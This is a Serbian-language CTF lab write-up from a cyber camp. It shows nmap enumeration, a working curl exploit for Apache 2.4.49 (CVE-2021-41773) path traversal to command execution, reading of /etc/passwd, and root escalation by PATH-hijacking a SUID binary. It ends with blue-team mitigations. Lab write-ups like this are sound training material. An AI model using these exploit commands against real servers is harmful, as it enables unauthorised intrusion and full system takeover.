# Hub201 × SajberEdu — Winter Cyber Camp, Dan 2 (Ofanzivna bezbednost)

Writeup za 2. dan naprednog treka.

> **Napomena:** Sve je rađeno u izolovanom, legalnom lab okruženju kampa. Nijedan sistem van poligona nije dirani.
>
> Flagovi su namerno izostavljeni iz ovog writeup-a.

---

## R1 — Enumeracija

Počinjemo klasičnim skeniranjem. U mreži su dva targeta: `decoy` i `srv`.

Brzo skeniranje otkriva da su na oba otvoreni portovi **22 (SSH)** i **80 (HTTP)**:

```text
$ nmap decoy
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

$ nmap srv
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

Detaljnije skeniranje sa detekcijom servisa i default skriptama (`-sC -sV`):

```text
$ nmap -sC -sV decoy -p22,80
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.58 ((Debian))
|_http-title: Poligon · pomoćni servis

$ nmap -sC -sV srv -p22,80
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.49 ((Debian))
|_http-title: Poligon · interni servis
```

Ključno zapažanje: `srv` koristi **Apache 2.4.49**. Pošto je to konkretna, pomalo zastarela verzija, prvo što sam uradio je da je iskucam u Google (npr. `apache httpd 2.4.49 exploitdb`) i proverim da li za nju postoji poznata ranjivost. Nakon kratkog pretraživanja, među prvim rezultatima je iskočio Exploit-DB unos koji direktno pogađa baš tu verziju.

> `decoy` (2.4.58) je mamac — ime targeta i novija, zakrpljena verzija su namerno tu da odvuku pažnju. Pravi cilj je `srv`.

Tako sam, pretragom javnih baza ranjivosti za Apache 2.4.49, došao do:

- **CVE-2021-41773** — Apache HTTP Server Path Traversal / RCE (kad je `cgi-bin` dostupan, vodi do izvršavanja komandi).

![Exploit-DB rezultat za Apache 2.4.49](images/exploitdb-2.4.49.png)

---

## R2 — Prvi pristup (RCE preko CVE-2021-41773)

### Kako ranjivost radi

CVE-2021-41773 je path traversal nastao zbog nepravilne normalizacije putanje u Apache 2.4.49. Napadač koristi **enkodiranu tačku** (`%2e`) da "pobegne" iz web root-a:

```
.%2e/   →  dekodira se u  ../
```

Pošto je na `srv` dostupan `cgi-bin`, path traversal se može dovesti do **izvršavanja komandi**: putanjom se dođe do interpretera (`/bin/sh`), a komanda se prosleđe kroz telo POST zahteva.

### PoC (ExploitDB, CVE-2021-41773)

Referentna skripta izvršava komandu ovako:

```bash
curl -s --path-as-is -d "echo Content-Type: text/plain; echo; $CMD" \
  "$HOST/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e$PATH"
```

Pošto je ranjiv samo `srv` i nemamo editor na mašini, komandu kucamo direktno iz terminala, u svedenom obliku:

```bash
curl 'srv/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' -d 'A=|echo;<KOMANDA>'
```

### Potvrda ranjivosti — čitanje `/etc/passwd`

```text
$ curl 'srv/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' -d 'A=|echo;cat /etc/passwd'
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
www:x:1000:1000::/home/www:/bin/sh
```

Radi. Vidimo i korisnika `www` (uid 1000) sa home-om `/home/www`.

### Izvršavanje komandi

```text
$ curl 'srv/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' -d 'A=|echo;whoami'
www
```

Izvršavamo komande kao korisnik **`www`**.

### User flag

```text
$ curl 'srv/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' -d 'A=|echo;cat /home/www/user_flag'
WSK{...}   # flag izostavljen
```

Pročitan je **user flag** (R2).

---

## R3 — Root (Privilege Escalation preko SUID + PATH hijacking)

Cilj: `/root/root_flag`. Kao `www` ga ne možemo čitati, pa tražimo put do root-a.

### Enumeracija puteva za eskalaciju

`sudo` ne postoji:

```text
$ curl 'srv/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' -d 'A=|echo;sudo -l'
/bin/sh: 1: sudo: not found
```

Tražimo SUID binarne fajlove (pokreću se sa pravima vlasnika, ovde root):

```text
$ curl 'srv/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' -d 'A=|echo;find / -perm -4000 -type f 2>/dev/null'
/usr/local/bin/syscheck     ← nestandardno!
/usr/bin/newgrp
/usr/bin/chsh
/usr/bin/mount
/usr/bin/umount
/usr/bin/su
/usr/bin/chfn
/usr/bin/passwd
/usr/bin/gpasswd
```

Sve osim `/usr/local/bin/syscheck` su standardni sistemski SUID programi. `syscheck` je prilagođeni ("studijski") binar — kandidat za ranjivost.

### Analiza `syscheck`

Target nema `strings`, pa fajl **prebacujemo kod sebe** (čitamo ga preko RCE-a i snimamo lokalno) i analiziramo na svojoj mašini:

```text
$ curl 'srv/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' -d 'A=|echo;cat /usr/local/bin/syscheck' -o syscheck
$ strings syscheck
...
setgid
setuid
execvp
...
syscheck: provera servisa u toku...
syscheck: setuid
syscheck: ps
```

Zaključci iz `strings`:
- `setuid`/`setgid` → program diže privilegije (na root).
- `execvp` → poziva neki program, i to **po imenu** (bez pune putanje).
- string `ps` → poziva baš `ps`.

Pokretanje potvrđuje:

```text
$ curl 'srv/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' -d 'A=|echo;syscheck'
syscheck: provera servisa u toku...
  PID TTY          TIME CMD
    1 ?        00:00:01 python3
  103 ?        00:00:00 sh
  106 ?        00:00:00 ps
```

### Ranjivost: PATH hijacking

`syscheck` je SUID root i poziva `ps` **preko `execvp`, bez apsolutne putanje**. `execvp` traži `ps` redom po direktorijumima iz promenljive `PATH`. Ako ubacimo svoj direktorijum **na početak `PATH`-a**, naš lažni `ps` će biti pronađen prvi — i izvršiti se **kao root** (jer je `syscheck` već uradio `setuid(0)`).

> Bitno: SUID ne čisti `PATH` (za razliku od `LD_PRELOAD`/`LD_LIBRARY_PATH` u secure-execution režimu), pa je ovaj napad moguć.

### Izrada payloada

`echo` ne podržava prelom reda, a skripta mora da ima shebang u prvom redu. Zato skriptu pravimo lokalno pomoću `printf` (koji razume `\n`) i enkodiramo je u **base64** — tako izbegavamo i pakao sa navodnicima u `curl`-u, i ručni prelom redova:

```text
$ printf '#!/bin/sh\ncat /root/root_flag\n' | base64 -w0; echo
IyEvYmluL3NoCmNhdCAvcm9vdC9yb290X2ZsYWcK
```

Na meti dekodiramo string u `/tmp/ps` (folder u koji `www` sme da piše):

```text
$ curl 'srv/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' \
  -d 'A=|echo;echo IyEvYmluL3NoCmNhdCAvcm9vdC9yb290X2ZsYWcK | base64 -d > /tmp/ps'

$ curl 'srv/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' -d 'A=|echo;cat /tmp/ps'
#!/bin/sh
cat /root/root_flag

$ curl 'srv/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' -d 'A=|echo;chmod +x /tmp/ps'
```

### Zamka: svaki zahtev je svež shell

prvo sam probao da u jednom zahtevu uradim export PATH-a, pa u sledecem da pokrenem syscheck, ali to nije radilo:

```text
$ curl ... -d 'A=|echo;export PATH=/tmp:$PATH'
$ curl ... -d 'A=|echo;echo $PATH'
/usr/local/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

ovde uvidjam gresku da taj PATH ne vazi za sledeci shell, to jest ne save-uje se — svaki curl je svoj shell koji odmah umre. tako da cemo morati sve da izvrsavamo odjednom, u istom zahtevu:

```text
$ curl 'srv/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' \
  -d 'A=|echo;export PATH=/tmp:$PATH; syscheck'

syscheck: provera servisa u toku...
WSK{...}   # flag izostavljen
```

Umesto tabele procesa, `syscheck` je kao root izvršio **naš** `ps` → pročitan **root flag** (R3).

---

## Rezime lanca napada

```
nmap enumeracija
   └─ srv: Apache 2.4.49  →  CVE-2021-41773 (path traversal → RCE)
         └─ RCE kao 'www'  →  user flag
               └─ SUID root 'syscheck' poziva 'ps' bez pune putanje
                     └─ PATH hijacking (lažni /tmp/ps)  →  root flag
```

---

## Odbrana / mitigacije (blue team)

**R2 — CVE-2021-41773:**
- Ažurirati Apache (2.4.49 → 2.4.51+; 2.4.50 nije dovoljno).
- Podrazumevano zabraniti pristup van web root-a (`Require all denied` na `/`), ne izlagati `cgi-bin` bez potrebe.

**R3 — SUID / PATH hijacking:**
- Izbegavati SUID binarne fajlove kad god je moguće; `syscheck` ne bi trebalo da ima SUID bit.
- Interne programe pisati tako da pozivaju komande **punom putanjom** (`/usr/bin/ps`), a ne po imenu.
- U SUID programima postaviti bezbedan, fiksan `PATH` (i očistiti okruženje) pre `execvp`.
- Poligonski princip: lanac preseći na **svakoj karici** (ulaz → eskalacija), ne osloniti se na jednu kontrolu.


---

## Bonus

Bonus lanac "Poslednji build" (BN2B/BN2C/BN2D) je u zasebnom fajlu: [BONUS.md](BONUS.md) *(u toku)*.
